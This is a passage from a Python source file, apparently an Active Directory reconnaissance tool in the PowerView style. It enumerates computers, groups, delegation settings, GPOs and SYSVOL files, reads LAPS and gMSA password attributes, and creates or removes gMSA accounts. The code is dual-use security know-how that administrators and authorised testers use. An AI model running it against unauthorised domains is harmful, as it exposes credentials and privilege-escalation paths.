		if include_laps or laps_filter:
			laps_feature = self._resolve_schema_feature('LAPS', LAPS_SCHEMA_VARIANTS)
			if laps_filter and not laps_feature:
				return []
			if laps_feature:
				if laps_filter:
					ldap_filter += laps_feature.presence_filter
				properties.update(laps_feature.properties)

		if include_ip and not any(prop.lower() == 'dnshostname' for prop in properties):
			properties.add('dnsHostName')

		ldap_filter = f'(&(objectClass=computer){identity_filter}{ldap_filter})'
		logging.debug(f'[Get-DomainComputer] LDAP search filter: {ldap_filter}')
		entries = self.ldap_session.extend.standard.paged_search(
			searchbase,
			ldap_filter,
			attributes=list(properties),
			paged_size = 1000,
			generator=True,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)
		if include_ip:
			self._append_computer_ip_addresses(entries, no_cache=no_cache)
		for entry in entries:

			try:
				if "msDS-AllowedToActOnBehalfOfOtherIdentity" in entry.get("attributes", {}):
					val = entry["attributes"]["msDS-AllowedToActOnBehalfOfOtherIdentity"]
					if val is not None:
						if isinstance(val, list):
							resolved_vals = []
							for v in val:
								if isinstance(v, str) and is_sid(v):
									resolved_vals.append(self.convertfrom_sid(v))
								elif isinstance(v, bytes):
									resolved_vals.extend(RBCD({'attributes': {'msDS-AllowedToActOnBehalfOfOtherIdentity': v}}).read())
								else:
									resolved_vals.append(v)
							entry["attributes"]["msDS-AllowedToActOnBehalfOfOtherIdentity"] = resolved_vals
						elif isinstance(val, str) and is_sid(val):
							entry["attributes"]["msDS-AllowedToActOnBehalfOfOtherIdentity"] = self.convertfrom_sid(val)
						elif isinstance(val, bytes):
							entry["attributes"]["msDS-AllowedToActOnBehalfOfOtherIdentity"] = [self.convertfrom_sid(s) for s in RBCD(entry).read()]
			except Exception:
				pass

			try:
				if "msDS-GroupMSAMembership" in entry.get("attributes", {}):
					gmsa_val = entry["attributes"]["msDS-GroupMSAMembership"]
					if isinstance(gmsa_val, list):
						entry["attributes"]["msDS-GroupMSAMembership"] = [self.convertfrom_sid(s) if isinstance(s, str) else s for s in gmsa_val]
					elif isinstance(gmsa_val, str):
						entry["attributes"]["msDS-GroupMSAMembership"] = self.convertfrom_sid(gmsa_val)
			except Exception:
				pass
		
		return entries

	def _append_computer_ip_addresses(self, entries, no_cache=False):
		def value(record, name):
			# Cached entries are plain dictionaries, unlike LDAP's case-insensitive maps.
			attributes = record.get('attributes', {})
			result = next((val for key, val in attributes.items() if key.lower() == name.lower()), None)
			return result[0] if isinstance(result, list) and result else result

		def dns_name(name):
			return name.rstrip('.').lower() if isinstance(name, str) else ''

		computers = {}
		for entry in entries:
			hostname = dns_name(value(entry, 'dnsHostName'))
			if hostname:
				computers.setdefault(hostname, []).append(entry)
		if not computers:
			return

		try:
			zones = self.get_domaindnszone(no_cache=no_cache) or []
		except Exception as error:
			if self.args.stack_trace:
				raise
			logging.debug(f'[Get-DomainComputer] Cannot read DNS zones: {error}')
			return

		zone_names = {dns_name(value(zone, 'name')) for zone in zones}
		zone_names.discard('')
		by_zone = {}
		for hostname in computers:
			# A delegated child zone takes precedence over its parent zone.
			matches = [zone for zone in zone_names if hostname == zone or hostname.endswith('.' + zone)]
			if matches:
				by_zone.setdefault(max(matches, key=len), set()).add(hostname)

		for zone, hostnames in by_zone.items():
			try:
				records = self.get_domaindnsrecord(zonename=zone, record_type='A', no_cache=no_cache) or []
			except Exception as error:
				if self.args.stack_trace:
					raise
				logging.debug(f'[Get-DomainComputer] Cannot read DNS records for {zone}: {error}')
				continue
			addresses = {}
			for record in records:
				node = dns_name(value(record, 'name'))
				address = value(record, 'Address')
				if not node or not address:
					continue
				fqdn = zone if node == '@' else node + '.' + zone
				if fqdn in hostnames:
					resolved = addresses.setdefault(fqdn, [])
					if address not in resolved:
						resolved.append(address)
			for hostname, resolved in addresses.items():
				for entry in computers[hostname]:
					entry['attributes']['IPAddress'] = resolved[0] if len(resolved) == 1 else list(resolved)

	def get_domaingmsa(self, identity=None, properties=None, searchbase=None, args=None, no_cache=False, no_vuln_check=False, raw=False):
		def_prop = [
			"sAMAccountName",
			"objectSid",
			"dnsHostName",
			"msDS-GroupMSAMembership",
			"msDS-ManagedPassword"
		]

		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		if properties is None:
			properties = def_prop
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		if identity is None and args and hasattr(args, 'identity') and args.identity:
			identity = args.identity

		entries = self.get_domainobject(
			identity=identity,
			properties=properties,
			ldap_filter="(&(objectClass=msDS-GroupManagedServiceAccount))",
			searchbase=searchbase,
			args=args,
			sd_flag=0x05,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		logging.debug("[Get-DomainGMSA] Found %d object(s) with gmsa attribute" % (len(entries)))
		for entry in entries:
			if entry.get("attributes",{}).get("msDS-GroupMSAMembership"):
				msds_group = entry["attributes"]["msDS-GroupMSAMembership"]
				if isinstance(msds_group, list):
					resolved_sids = []
					for sid in msds_group:
						resolved_sids.append(self.convertfrom_sid(sid))
					entry["attributes"]["msDS-GroupMSAMembership"] = resolved_sids
				else:
					entry["attributes"]["msDS-GroupMSAMembership"] = self.convertfrom_sid(msds_group)
		return entries

	def add_domaingmsa(self, identity=None, principals_allowed_to_retrieve_managed_password=None, dnshostname=None, basedn=None, args=None):
		MSA = _lazy('MSA')
		dnshostname = args.dnshostname if args and hasattr(args, 'dnshostname') and args.dnshostname else dnshostname
		principals_allowed_to_retrieve_managed_password = args.principals_allowed_to_retrieve_managed_password if args and hasattr(args, 'principals_allowed_to_retrieve_managed_password') and args.principals_allowed_to_retrieve_managed_password else principals_allowed_to_retrieve_managed_password
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.add_domaingmsa(identity=ident, principals_allowed_to_retrieve_managed_password=principals_allowed_to_retrieve_managed_password, dnshostname=dnshostname, basedn=basedn, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		basedn = args.basedn if args and hasattr(args, 'basedn') and args.basedn else basedn

		if not identity:
			raise ValueError("[Add-DomainGMSA] -Identity is required")

		parent_dn_entries = f"CN=Managed Service Accounts,{self.root_dn}"
		if basedn:
			if is_dn(basedn):
				parent_dn_entries = basedn
			else:
				logging.error(f"[Add-DomainGMSA] -BaseDN '{basedn}' is not a valid DN")
				return False

		try:
			dmsa_attrs = {
				'objectClass': [
					'top',
					'person',
					'organizationalPerson',
					'user',
					'computer',
					'msDS-GroupManagedServiceAccount'
				],
				'objectCategory': f'CN=ms-DS-Group-Managed-Service-Account,{self.schema_dn}',
				'sAMAccountName': f"{identity}$" if not identity.endswith('$') else identity,
				'cn': identity,
				'userAccountControl': 0x1000,  # WORKSTATION_TRUST_ACCOUNT
				'dNSHostName': f"{identity}.{self.domain}" if not dnshostname else dnshostname,
				'msDS-ManagedPasswordInterval': 30,
				'msDS-SupportedEncryptionTypes': 28, # RC4-HMAC,AES128,AES256
			}

			if principals_allowed_to_retrieve_managed_password:
				principal_entries = self.get_domainobject(
					identity=principals_allowed_to_retrieve_managed_password,
					properties=['objectSid']
				)
				if len(principal_entries) == 0:
					logging.error(f"[Add-DomainGMSA] Principal {principals_allowed_to_retrieve_managed_password} not found")
					return False
				elif len(principal_entries) > 1:
					logging.error(f"[Add-DomainGMSA] More than one principal {principals_allowed_to_retrieve_managed_password} found")
					return False

				principal_sid = principal_entries[0].get("attributes", {}).get("objectSid")
				if not principal_sid:
					logging.error(f"[Add-DomainGMSA] Principal {principals_allowed_to_retrieve_managed_password} has no objectSid")
					return False

				msa_membership = MSA.create_msamembership(principal_sid)
				dmsa_attrs['msDS-GroupMSAMembership'] = msa_membership
			
			dmsa_dn = f"CN={identity},{parent_dn_entries}"
			logging.debug(f"[Add-DomainGMSA] Creating GMSA account at {dmsa_dn}")
			for attr in dmsa_attrs:
				logging.debug(f"{attr}:{dmsa_attrs[attr]}")
				
			result = self.ldap_session.add(
				dmsa_dn, 
				None,  
				dmsa_attrs
			)
			
			if not result:
				logging.error(f"[Add-DomainGMSA] Failed to create GMSA: {self.ldap_session.result}")
				return False
			
			logging.info(f"[Add-DomainGMSA] Successfully created GMSA account {identity}")
			return True
					
		except Exception as e:
			if self.args.stack_trace:
				raise e
			logging.error(f"[Add-DomainGMSA] Error creating GMSA: {str(e)}")
			return False 

	def remove_domaingmsa(self, identity=None, searchbase=None, args=None):
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.remove_domaingmsa(identity=ident, searchbase=searchbase, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		searchbase = args.searchbase if args and hasattr(args, 'searchbase') and args.searchbase else searchbase
		if not identity:
			raise ValueError("[Remove-DomainGMSA] -Identity is required")

		if not is_dn(identity):
			logging.debug(f"[Remove-DomainGMSA] GMSA account {identity} is not a DN, searching for it")
			entries = self.get_domainobject(
				identity=identity,
				ldap_filter="(objectClass=msDS-GroupManagedServiceAccount)",
				properties=[
					'objectSid',
					'distinguishedName'
				],
				searchbase=searchbase,
				args=args
			)
			if len(entries) == 0:
				logging.error(f"[Remove-DomainGMSA] GMSA account {identity} not found")
				return False
			elif len(entries) > 1:
				logging.error(f"[Remove-DomainGMSA] More than one GMSA account {identity} found")
				return False
			entry_dn = entries[0].get("attributes", {}).get("distinguishedName")
		else:
			entry_dn = identity

		if not entry_dn:
			logging.error(f"[Remove-DomainGMSA] GMSA account {identity} has no distinguished name")
			return False

		logging.warning(f"[Remove-DomainGMSA] Removing GMSA account {identity}")
		succeeded = self.ldap_session.delete(entry_dn)
		if not succeeded:
			logging.error(f"[Remove-DomainGMSA] Failed to remove GMSA account {identity}: {self.ldap_session.result}")
			return False

		logging.info(f"[Remove-DomainGMSA] Successfully removed GMSA account {identity}")
		return True

	def get_domainrbcd(self, identity=None, args=None, no_cache=False, no_vuln_check=False, raw=True):
		RBCD = _lazy('RBCD')
		properties = [
			"sAMAccountName",
			"sAMAccountType",
			"objectSID",
			"userAccountControl",
			"distinguishedName",
			"servicePrincipalName",
			"msDS-AllowedToActOnBehalfOfOtherIdentity"
		] 

		entries = []
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn

		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		if identity is None and args and hasattr(args, 'identity') and args.identity:
			identity = args.identity

		# get source identity
		extra_filter = getattr(args, 'ldapfilter', None)
		rbcd_filter = f"(&(msDS-AllowedToActOnBehalfOfOtherIdentity=*){extra_filter})" if extra_filter else "(msDS-AllowedToActOnBehalfOfOtherIdentity=*)"
		sourceObj = self.get_domainobject(
			identity=identity,
			properties=properties,
			searchbase=searchbase,
			ldap_filter=rbcd_filter,
			sd_flag=0x05,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		logging.debug("[Get-DomainRBCD] Found %d object(s) with msDS-AllowedToActOnBehalfOfOtherIdentity attribute" % (len(sourceObj)))

		if not sourceObj:
			return

		for source in sourceObj:
			# resolve msDS-AllowedToActOnBehalfOfOtherIdentity
			parser = RBCD(source)
			sids = parser.read() or []

			source_attrs = source.get("attributes", {})
			base_entry = {
				"SourceName": source_attrs.get("sAMAccountName"),
				"SourceType": source_attrs.get("sAMAccountType"),
				"SourceSID": source_attrs.get("objectSid"),
				"SourceAccountControl": source_attrs.get("userAccountControl"),
				"SourceDistinguishedName": source_attrs.get("distinguishedName"),
				"ServicePrincipalName": source_attrs.get("servicePrincipalName"),
			}

			for sid in sids:
				entry = {
					**base_entry,
					"DelegatedName": None,
					"DelegatedType": None,
					"DelegatedSID": sid,
					"DelegatedAccountControl": None,
					"DelegatedDistinguishedName": None,
				}
				# resolve sid from delegateObj across domain root
				delegateObj = self.get_domainobject(identity=sid, properties=properties, searchbase=self.root_dn)
				if len(delegateObj) == 0:
					logging.warning(f"[Get-DomainRBCD] Delegated object not found for {sid}")
				elif len(delegateObj) > 1:
					logging.warning(f"[Get-DomainRBCD] More than one delegated object found for {sid}")
				else:
					delegate = delegateObj[0].get("attributes", {})
					entry["DelegatedName"] = delegate.get("sAMAccountName")
					entry["DelegatedType"] = delegate.get("sAMAccountType")
					entry["DelegatedSID"] = delegate.get("objectSid")
					entry["DelegatedAccountControl"] = delegate.get("userAccountControl")
					entry["DelegatedDistinguishedName"] = delegate.get("distinguishedName")

				entries.append({"attributes": entry})
		return entries

	def get_domainwds(self, identity=None, properties=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False, args=None):
		"""
		List WDS servers which can host Distribution Points or MDT shares.
		"""
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else (searchbase or self.root_dn)
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		logging.debug(f"[Get-DomainWDS] Using search base: {searchbase}")

		ldap_filter = ""
		identity_filter = ""

		identity_values = self._resolve_identity_values(identity, args)
		if identity_values:
			identity_filter = self._build_identity_filter(
				identity_values,
				lambda value: f"(|(|(samAccountName={value})(name={value})(distinguishedName={value})))"
			)

		if args and getattr(args, 'ldapfilter', None):
			ldap_filter += f"{args.ldapfilter}"
			logging.debug(f'[Get-DomainWDS] Using additional LDAP filter: {args.ldapfilter}')

		ldap_filter = f'(&(|(objectclass=intellimirrorSCP)(cn=*-Remote-Installation-Services)){identity_filter}{ldap_filter})'
		logging.debug(f'[Get-DomainWDS] LDAP search filter: {ldap_filter}')
		wds_servers = self.ldap_session.extend.standard.paged_search(
			searchbase,
			ldap_filter,
			attributes=[
				'netbootServer', 
				'netbootAllowNewClients', 
				'netbootAnswerOnlyValidClients', 
				'netbootAnswerRequests', 
				'netbootCurrentClientCount', 
				'netbootLimitClients', 
				'netbootMaxClients'
			], 
			paged_size=1000, 
			generator=True, 
			search_scope=search_scope, 
			no_cache=no_cache, 
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		if len(wds_servers) == 0:
			logging.debug("[Get-DomainWDS] No WDS servers found")
			return

		logging.debug(f"[Get-DomainWDS] Found {len(wds_servers)} object(s) with WDS attribute")

		entries = []
		for server in wds_servers:
			wds_dn = server.get("attributes", {}).get("netbootServer")

			if not wds_dn:
				continue

			entries.extend(self.get_domaincomputer(
				identity=wds_dn,
				properties=properties,
				searchbase=searchbase,
				no_cache=no_cache,
				no_vuln_check=no_vuln_check,
				raw=raw
			))
		return entries

	def get_domaingroup(self, args=None, properties=None, identity=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		def_prop = [
			'adminCount',
			'cn',
			'description',
			'distinguishedName',
			'groupType',
			'instanceType',
			'member',
			'objectCategory',
			'objectGUID',
			'objectSid',
			'sAMAccountName',
			'sAMAccountType',
			'name',
			'objectClass'
		]

		if args and hasattr(args, 'properties') and args.properties:
			properties = set(args.properties)
		else:
			properties = set(properties or def_prop)
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn

		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		logging.debug(f"[Get-DomainGroup] Using search base: {searchbase}")
		
		ldap_filter = ""
		identity_filter = ""

		identity_values = self._resolve_identity_values(identity, args)
		if identity_values:
			def build_identity_filter(value):
				if is_dn(value):
					return f"(distinguishedName={value})"
				if is_sid(value):
					return f"(objectSid={value})"
				return f"(|(samAccountName={value})(name={value})(cn={value}))"
			identity_filter = self._build_identity_filter(identity_values, build_identity_filter)

		if args:
			if getattr(args, 'admincount', False):
				ldap_filter += f"(admincount=1)"
			if getattr(args, 'ldapfilter', None):
				ldap_filter += f"{args.ldapfilter}"
				logging.debug(f'[Get-DomainGroup] Using additional LDAP filter: {args.ldapfilter}')
			if getattr(args, 'memberidentity', None):
				entries = self.get_domainobject(identity=args.memberidentity, properties=['distinguishedName'])
				if len(entries) == 0:
					logging.info("Member identity not found. Try to use DN")
					return []
				memberidentity_dn = entries[0]['attributes']['distinguishedName']
				ldap_filter += f"(member={escape_filter_chars(memberidentity_dn)})"
				logging.debug(f'[Get-DomainGroup] Filter is based on member property {ldap_filter}')

		ldap_filter = f'(&(objectCategory=group){identity_filter}{ldap_filter})'
		logging.debug(f'[Get-DomainGroup] LDAP search filter: {ldap_filter}')
		return self.ldap_session.extend.standard.paged_search(
			searchbase,
			ldap_filter,
			attributes=list(properties), 
			paged_size=1000, 
			generator=True, 
			search_scope=search_scope, 
			no_cache=no_cache, 
			no_vuln_check=no_vuln_check,
			raw=raw
		)

	def get_domainforeigngroupmember(self, args=None):
		domain = self.get_domain()
		if not domain:
			logging.error("[Get-DomainForeignGroupMember] Could not retrieve domain object")
			return
		cur_domain_sid = domain[0]['attributes']['objectSid']

		group_members = self.get_domaingroupmember(identity='*', multiple=True)
		if not group_members:
			logging.info("[Get-DomainForeignGroupMember] No group members found")
			return

		new_entries = []
		for member in group_members:
			member_sid = member['attributes'].get('MemberSID') or ''
			# Normalise to string in case ldap3 returned bytes
			if isinstance(member_sid, bytes):
				member_sid = member_sid.decode('utf-8', errors='replace')
			if member_sid and cur_domain_sid not in member_sid:
				new_entries.append(member)

		return new_entries

	def get_domainforeignuser(self, args=None):
		domain_users = self.get_domainuser()

		entries = []
		failed_domains = set()
		for user in domain_users:
			user_san = user['attributes']['sAMAccountName']
			user_memberof = user['attributes'].get('memberOf', [])
			if isinstance(user_memberof, str):
				user_memberof = [user_memberof]
			if not user_memberof:
				continue

			for group in user_memberof:
				group_domain = dn2domain(group)
				group_root_dn = dn2rootdn(group)
				if group_domain.casefold() != self.domain.casefold():
					try:
						ldap_session = self._get_foreign_ldap_session(
							group_domain, timeout=10, local_failed=failed_domains
						)
					except Exception as e:
						logging.warning(f"[Get-DomainForeignUser] Cannot reach domain {group_domain}: {e}")
						# Add a stub entry with available info
						entries.append(
							{'attributes':{
									'UserDomain': dn2domain(user['attributes']['distinguishedName']),
									'UserName': user_san,
									'UserDistinguishedName': user['attributes']['distinguishedName'],
									'GroupDomain': group_domain,
									'GroupName': group.split(',')[0].split('=')[-1] if '=' in group else group,
									'GroupDistinguishedName': group
								}
							 }
							)
						continue
					ldap_filter = f"(&(objectCategory=group)(distinguishedName={escape_filter_chars(group)}))"
					with session_lock(ldap_session):
						succeed = ldap_session.search(group_root_dn, ldap_filter, attributes='*')
						if not succeed:
							logging.error("[Get-DomainForeignUser] Failed ldap query")
							continue
						if not ldap_session.entries:
							continue
						ent = ldap_session.entries[0]
					entries.append(
							{'attributes':{
									'UserDomain': dn2domain(user['attributes']['distinguishedName']),
									'UserName': user_san,
									'UserDistinguishedName': user['attributes']['distinguishedName'],
									'GroupDomain': group_domain,
									'GroupName': ent['name'].value,
									'GroupDistinguishedName': group
								}
							 }
							)

		return entries

	def get_domaingroupmember(self, identity, multiple=False, no_cache=False, no_vuln_check=False, raw=False, args=None):
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		if identity is None and args and hasattr(args, 'identity') and args.identity:
			identity = args.identity

		# get the identity group information
		entries = self.get_domaingroup(
			identity=identity,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

		if len(entries) == 0:
			logging.warning("[Get-DomainGroupMember] No group found")
			return
		if len(entries) > 1 and not multiple:
			logging.warning("[Get-DomainGroupMember] Multiple group found. Probably try searching with distinguishedName")
			return

		new_entries = []
		for ent in entries:
			haveForeign = False
			group_identity_sam = ent['attributes']['sAMAccountName']
			group_identity_dn = ent['attributes']['distinguishedName']
			group_members = ent['attributes'].get('member') or []
			if isinstance(group_members, str):
				group_members = [group_members]
			
			for dn in group_members:
				if len(dn) != 0 and dn2domain(dn).casefold() != self.domain.casefold():
					haveForeign = True
					break

			if haveForeign:
				failed_domains = set()
				for member_dn in group_members:
					member_root_dn = dn2rootdn(member_dn)
					member_domain = dn2domain(member_dn)
					ldap_filter = f"(&(objectCategory=*)(|(distinguishedName={escape_filter_chars(member_dn)})))"

					if len(member_domain) != 0 and member_domain.casefold() != self.domain.casefold():
						# Try to resolve foreign member via cross-domain LDAP with bounded timeout
						# and cached negative failures for unreachable domains.
						try:
							ldap_session = self._get_foreign_ldap_session(
								member_domain, timeout=10, local_failed=failed_domains
							)
						except Exception as e:
							logging.warning(f"[Get-DomainGroupMember] Cannot reach domain {member_domain} for foreign member {member_dn}: {e}")
							# Build a stub entry from the DN itself so we don't lose the member
							stub_infos = {
								'GroupDomainName': group_identity_sam,
								'GroupDistinguishedName': group_identity_dn,
								'MemberDomain': member_domain,
								'MemberName': member_dn.split(',')[0].split('=')[-1] if '=' in member_dn else member_dn,
								'MemberDistinguishedName': member_dn,
								'MemberSID': '(unresolvable — foreign domain unreachable)',
							}
							new_entries.append({'attributes': stub_infos})
							continue
						with session_lock(ldap_session):
							succeed = ldap_session.search(member_root_dn, ldap_filter, attributes='*')
							if not succeed:
								logging.error(f"[Get-DomainGroupMember] Failed to query for {member_dn}")
								continue
							member_entries = ldap_session.entries
					else:
						member_entries = self.ldap_session.extend.standard.paged_search(
							self.root_dn,
							ldap_filter,
							attributes=['userPrincipalName', 'sAMAccountName', 'distinguishedName', 'objectSid'],
							paged_size = 1000,
							generator=True,
							no_cache=no_cache
						)

					for member_ent in member_entries:
						attr = {}
						member_infos = {}
						member_infos['GroupDomainName'] = group_identity_sam
						member_infos['GroupDistinguishedName'] = group_identity_dn
						# Handle both ldap3 Entry objects (.value) and dict-style entries
						try:
							member_infos['MemberDomain'] = member_ent['userPrincipalName'].value.split("@")[-1]
						except (AttributeError, KeyError, TypeError):
							try:
								member_infos['MemberDomain'] = member_ent['attributes']['userPrincipalName'].split("@")[-1]
							except (KeyError, TypeError, AttributeError):
								member_infos['MemberDomain'] = member_domain or self.domain
						try:
							member_infos['MemberName'] = member_ent['sAMAccountName'].value
						except (AttributeError, KeyError, TypeError):
							try:
								member_infos['MemberName'] = member_ent['attributes']['sAMAccountName']
							except (KeyError, TypeError):
								pass
						try:
							member_infos['MemberDistinguishedName'] = member_ent['distinguishedName'].value
						except (AttributeError, KeyError, TypeError):
							try:
								member_infos['MemberDistinguishedName'] = member_ent['attributes']['distinguishedName']
							except (KeyError, TypeError):
								pass
						try:
							member_infos['MemberSID'] = member_ent['objectSid'].value
						except (AttributeError, KeyError, TypeError):
							try:
								member_infos['MemberSID'] = member_ent['attributes']['objectSid']
							except (KeyError, TypeError):
								pass

						attr['attributes'] = member_infos
						new_entries.append(attr.copy())
			else:
				ldap_filter = f"(&(objectCategory=*)(memberof:1.2.840.113556.1.4.1941:={escape_filter_chars(group_identity_dn)}))"
				member_entries = self.ldap_session.extend.standard.paged_search(
					self.root_dn,
					ldap_filter,
					attributes=['userPrincipalName', 'sAMAccountName', 'distinguishedName', 'objectSid'],
					paged_size=1000,
					generator=True,
					no_cache=no_cache
				)

				for entry in member_entries:
					attr = {}
					member_infos = {}
					member_infos['GroupDomainName'] = group_identity_sam
					member_infos['GroupDistinguishedName'] = group_identity_dn
					try:
						member_infos['MemberDomain'] = entry['attributes']['userPrincipalName'].split("@")[-1]
					except (KeyError, TypeError, AttributeError):
						member_infos['MemberDomain'] = self.domain
					try:
						member_infos['MemberName'] = entry['attributes']['sAMAccountName']
					except (KeyError, TypeError):
						pass
					try:
						member_infos['MemberDistinguishedName'] = entry['attributes']['distinguishedName']
					except (KeyError, TypeError):
						pass
					try:
						member_infos['MemberSID'] = entry['attributes']['objectSid']
					except (KeyError, TypeError):
						pass

					attr['attributes'] = member_infos
					new_entries.append(attr.copy())

		return new_entries

	def get_domaingpo(self, args=None, properties=None, identity=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		def_prop = [
			'objectClass',
			'cn',
			'distinguishedName',
			'instanceType',
			'whenCreated',
			'whenChanged',
			'displayName',
			'uSNCreated',
			'uSNChanged',
			'showInAdvancedViewOnly',
			'name',
			'objectGUID',
			'flags',
			'versionNumber',
			'systemFlags',
			'objectCategory',
			'isCriticalSystemObject',
			'gPCFunctionalityVersion',
			'gPCFileSysPath',
			'gPCMachineExtensionNames',
			'dSCorePropagationData'
		]
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		properties = set(properties or def_prop)
		ldap_filter = ""
		identity_filter = ""
		identity_values = self._resolve_identity_values(identity, args)
		if identity_values:
			identity_filter = self._build_identity_filter(
				identity_values,
				lambda value: f"(|(distinguishedName={value})(cn=*{value}*)(displayName={value}))"
			)

		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		
		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn

		extra_filter = getattr(args, 'ldapfilter', None)
		if extra_filter:
			logging.debug(f'[Get-DomainGPO] Using additional LDAP filter: {extra_filter}')
			ldap_filter += f"{extra_filter}"

		ldap_filter = f'(&(objectCategory=groupPolicyContainer){identity_filter}{ldap_filter})'
		logging.debug(f'[Get-DomainGPO] LDAP search filter: {ldap_filter}')
		return self.ldap_session.extend.standard.paged_search(
			searchbase,
			ldap_filter,
			attributes=list(properties),
			paged_size = 1000,
			generator=True,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)

	def get_domaingpolocalgroup(self, args=None, identity=None):
		chardet = _lazy('chardet')
		if identity is None and args and hasattr(args, 'identity') and args.identity:
			identity = args.identity
		new_entries = []
		entries = self.get_domaingpo(identity=identity)
		if not entries:
			logging.error("[Get-DomainGPOLocalGroup] No GPO object found")
			return

		smb_host = (
			getattr(self, 'dc_dnshostname', None) or self.dc_ip
			if self.use_kerberos
			else host2ip(self.dc_ip, self.nameserver, 3, use_system_ns=self.use_system_nameserver)
		)
		conn = self.conn.init_smb_session(smb_host)
		share = 'sysvol'

		for entry in entries:
			try:
				gpc_path = entry.get('attributes', {}).get('gPCFileSysPath')
				if not gpc_path:
					continue
				gpcfilesyspath = f"{gpc_path}\\MACHINE\\Microsoft\\Windows NT\\SecEdit\\GptTmpl.inf"
				filepath = ''.join(gpcfilesyspath.lower().split(share)[1:])
				fh = BytesIO()
				try:
					try:
						conn.getFile(share, filepath, fh.write)
					except Exception:
						continue
					output = fh.getvalue()
					encoding = chardet.detect(output)["encoding"]
					if not encoding:
						continue
					data_content = output.decode(encoding)
					found, infobject = parse_inicontent(filecontent=data_content)
					if found:
						grouped = {}
						for item in infobject:
							sid = item.get('sids', '')
							if sid not in grouped:
								grouped[sid] = {'memberof': '', 'members': ''}
							if item.get('memberof'):
								grouped[sid]['memberof'] = item['memberof']
							if item.get('members'):
								grouped[sid]['members'] = item['members']
						for sid, info in grouped.items():
							new_entries.append({
								'attributes': {
									'GPODisplayName': entry['attributes'].get('displayName'),
									'GPOName': entry['attributes'].get('name'),
									'GPOPath': gpc_path,
									'GroupName': self.convertfrom_sid(sid),
									'GroupSID': sid,
									'GroupMemberOf': f"{info['memberof']}" if info['memberof'] else "{}",
									'GroupMembers': f"{info['members']}" if info['members'] else "{}",
								}
							})
				finally:
					fh.close()
			except (ldap3.core.exceptions.LDAPKeyError, KeyError):
				pass
		return new_entries

	def get_domaingposettings(self, args=None, identity=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		"""
		Parse GPO settings from SYSVOL share
		Returns dictionary containing Machine and User configurations
		"""
		GPO = _lazy('GPO')
		chardet = _lazy('chardet')
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		if identity is None and args and hasattr(args, 'identity') and args.identity:
			identity = args.identity

		entries = self.get_domaingpo(
			identity=identity,
			searchbase=searchbase,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)
		if not entries:
			logging.error("[Get-GPOSettings] No GPO object found")
			return

		# Single SMB connection for all GPOs (same DC, same SYSVOL share)
		smb_host = (
			getattr(self, 'dc_dnshostname', None) or self.dc_ip
			if self.use_kerberos
			else host2ip(self.dc_ip, self.nameserver, 3, use_system_ns=self.use_system_nameserver)
		)
		conn = self.conn.init_smb_session(smb_host)
		share = 'sysvol'

		def _process_config_section(paths, base_path):
			config = {}
			for section, path in paths.items():
				file_path = base_path + path
				try:
					if section == 'Preferences':
